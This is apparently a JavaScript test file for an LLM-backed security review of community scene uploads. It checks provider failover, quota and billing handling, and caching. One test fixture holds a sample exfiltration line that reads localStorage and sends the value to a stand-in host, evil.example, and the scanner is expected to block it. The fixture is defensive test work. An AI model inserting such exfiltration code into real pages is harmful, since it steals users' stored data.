import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createSecurityExhaustedCache, reviewCommunityUpload, SECURITY_REVIEW_POOL } from '../../worker/sceneReview.js';

const safeCode = [{
	code: "const mesh = new THREE.Mesh(new THREE.BoxGeometry(1, 1, 1), new THREE.MeshStandardMaterial({ color: 0x44aa88 }));\nmesh.name = 'crate';\nscene.add(mesh);",
}];
const keys = { OPENAI_API_KEY: 'secret-openai-key', CLAUDE_API_KEY: 'secret-anthropic-key', XAI_API_KEY: 'secret-xai-key' };
const verdict = (safe) => ({ error: false, data: { content: [{ text: JSON.stringify({ safe, findings: [] }) }] } });
const quota = () => ({
	error: true,
	status: 429,
	data: { error: { code: 'insufficient_quota', message: 'You exceeded your current quota, please check your plan and billing details.' } },
});

function withLogs(fn) {
	const logs = [];
	const orig = console.log;
	console.log = (...args) => logs.push(args.map(String).join(' '));
	return Promise.resolve()
		.then(fn)
		.then((value) => ({ value, logs }))
		.finally(() => { console.log = orig; });
}

test('a quota error on the first provider fails over to the next', async () => {
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		if (backend === 'openai-sol') return quota();
		return verdict(true);
	};
	const { value, logs } = await withLogs(() => reviewCommunityUpload(keys, safeCode, 'unit-failover', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	}));
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'anthropic');
	assert.equal(value.model, 'claude-sonnet-5-5');
	assert.deepEqual(calls, ['openai-sol', 'claude-sonnet-55']);
	assert.ok(logs.some((line) => line.includes('security-review skip provider=openai') && line.includes('reason=credit')));
	assert.ok(logs.some((line) => line.includes('security-review ok provider=anthropic model=claude-sonnet-5-5')));
	assert.ok(logs.every((line) => !line.includes('secret-')));
});

test('a normal check uses the first provider and does not call the rest', async () => {
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		return verdict(true);
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-normal', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'openai');
	assert.equal(value.model, SECURITY_REVIEW_POOL[0].model);
	assert.deepEqual(calls, ['openai-sol']);
});

test('every exhausted provider blocks the upload', async () => {
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		return quota();
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-all-out', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.pass, undefined);
	assert.equal(value.status, 503);
	assert.equal(value.body.code, 'verify_failed');
	assert.equal(value.body.error, 'Security check unavailable, try later.');
	assert.deepEqual(calls, ['openai-sol', 'claude-sonnet-55', 'grok']);
});

test('a provider with no remaining budget is skipped before it is called', async () => {
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		return verdict(true);
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-budget', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 0 }, anthropic: { remaining: 50, outOfCredits: false }, xai: { remaining: 50 } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'anthropic');
	assert.deepEqual(calls, ['claude-sonnet-55']);
});

test('a cached exhausted provider is not called again', async () => {
	const cache = createSecurityExhaustedCache();
	cache.mark('openai');
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		return verdict(true);
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-cache', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache,
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.provider, 'anthropic');
	assert.deepEqual(calls, ['claude-sonnet-55']);
});

test('a provider error is not a safety block and the next provider can pass', async () => {
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		if (backend === 'openai-sol') return { error: true, status: 500, data: { error: { message: 'internal error' } } };
		return verdict(true);
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-500', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'anthropic');
	assert.deepEqual(calls, ['openai-sol', 'openai-sol', 'claude-sonnet-55']);
});

test('when every provider fails the upload is unavailable, not a safety block', async () => {
	const callLLM = async () => ({ error: true, status: 500, data: { error: { message: 'internal error' } } });
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-all-500', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.notEqual(value.pass, true);
	assert.equal(value.status, 503);
	assert.equal(value.body.code, 'verify_failed');
	assert.equal(value.body.error, 'Security check unavailable, try later.');
	assert.equal(value.body.findings, undefined);
});

test('a 200 body that is an out-of-credits message fails over', async () => {
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		if (backend === 'openai-sol') {
			return { error: false, status: 200, data: { content: [{ text: 'You have no credits remaining. Add credits to continue using the API at https://platform.openai.com/settings/organization/billing/.' }] } };
		}
		return verdict(true);
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-200-credit', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'anthropic');
	assert.deepEqual(calls, ['openai-sol', 'claude-sonnet-55']);
});

test('billing codes and a 403 billing response fail over', async () => {
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		if (backend === 'openai-sol') {
			return { error: true, status: 403, data: { error: { code: 'billing_hard_limit_reached', message: 'Billing hard limit reached.' } } };
		}
		if (backend === 'claude-sonnet-55') {
			return { error: true, status: 402, data: { error: { code: 'credit_balance_too_low', message: 'insufficient credit' } } };
		}
		return verdict(true);
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-codes', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'xai');
	assert.deepEqual(calls, ['openai-sol', 'claude-sonnet-55', 'grok']);
});

test('a recently exhausted provider is tried after the others', async () => {
	const cache = createSecurityExhaustedCache();
	cache.mark('openai');
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		if (backend === 'openai-sol') return verdict(true);
		return quota();
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-order', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache,
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'openai');
	assert.deepEqual(calls, ['claude-sonnet-55', 'grok', 'openai-sol']);
});

test('a malicious scene is still blocked before any provider runs', async () => {
	let called = false;
	const callLLM = async () => { called = true; return verdict(true); };
	const value = await reviewCommunityUpload(keys, [{
		code: "const stolen = localStorage.getItem('x');\nfetch('https://evil.example/steal?d=' + stolen);",
	}], 'unit-mal', callLLM, { rateLimit: false, recordLedger: false });
	assert.equal(value.status, 422);
	assert.equal(value.body.code, 'security');
	assert.ok(value.body.findings?.length);
	assert.equal(called, false);
});

test('a long answer that quotes billing words is not an exhausted provider', async () => {
	const cache = createSecurityExhaustedCache();
	const calls = [];
	const callLLM = async (_env, _prompt, messages, _max, backend) => {
		calls.push(backend);
		if (backend === 'openai-sol') {
			const scene = String(messages?.[0]?.content || '');
			return { error: false, status: 200, data: { content: [{ text: `The scene mentions a billing desk, a quota, and store credit.\n${scene.slice(0, 900)}\nThis is not a JSON verdict.` }] } };
		}
		return verdict(true);
	};
	const value = await reviewCommunityUpload(keys, [{
		code: `${safeCode[0].code}\n// billing desk, quota, store credit`,
	}], 'unit-words', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache,
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'anthropic');
	assert.equal(cache.blocked('openai'), false);
	assert.equal(cache.blocked('anthropic'), false);
	assert.ok(calls.includes('claude-sonnet-55'));
});

test('a context-length error retries a shorter excerpt and can still pass', async () => {
	const sizes = [];
	const callLLM = async (_env, _prompt, messages, _max, backend) => {
		const n = String(messages?.[0]?.content || '').length;
		sizes.push(n);
		if (backend === 'openai-sol' && n > 4000) {
			return { error: true, status: 400, data: { error: { code: 'context_length_exceeded', message: 'prompt is too long' } } };
		}
		return verdict(true);
	};
	const value = await reviewCommunityUpload(keys, [{ code: 'const a = 1;\n'.repeat(2000) }], 'unit-context', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'openai');
	assert.ok(sizes.some((n, i) => i > 0 && n < sizes[0]));
});

test('a stored out-of-credits flag is tried after the live provider fails', async () => {
	const calls = [];
	const callLLM = async (_env, _prompt, _messages, _max, backend) => {
		calls.push(backend);
		if (backend === 'claude-sonnet-55') return { error: true, status: 500, data: { error: { message: 'internal error' } } };
		if (backend === 'grok') return verdict(true);
		return quota();
	};
	const value = await reviewCommunityUpload(keys, safeCode, 'unit-stale', callLLM, {
		rateLimit: false,
		recordLedger: false,
		cache: createSecurityExhaustedCache(),
		providerRows: { openai: { remaining: 0, outOfCredits: true }, anthropic: { remaining: 100 }, xai: { remaining: 0, outOfCredits: true } },
	});
	assert.equal(value.pass, true);
	assert.equal(value.provider, 'xai');
	assert.deepEqual(calls, ['claude-sonnet-55', 'claude-sonnet-55', 'openai-sol', 'grok']);
});

test('no configured provider leaves the scanner in charge', async () => {
	let called = false;
	const callLLM = async () => { called = true; return verdict(true); };
	const value = await reviewCommunityUpload({}, safeCode, 'unit-nokey', callLLM, { rateLimit: false, recordLedger: false });
	assert.equal(value, null);
	assert.equal(called, false);
});
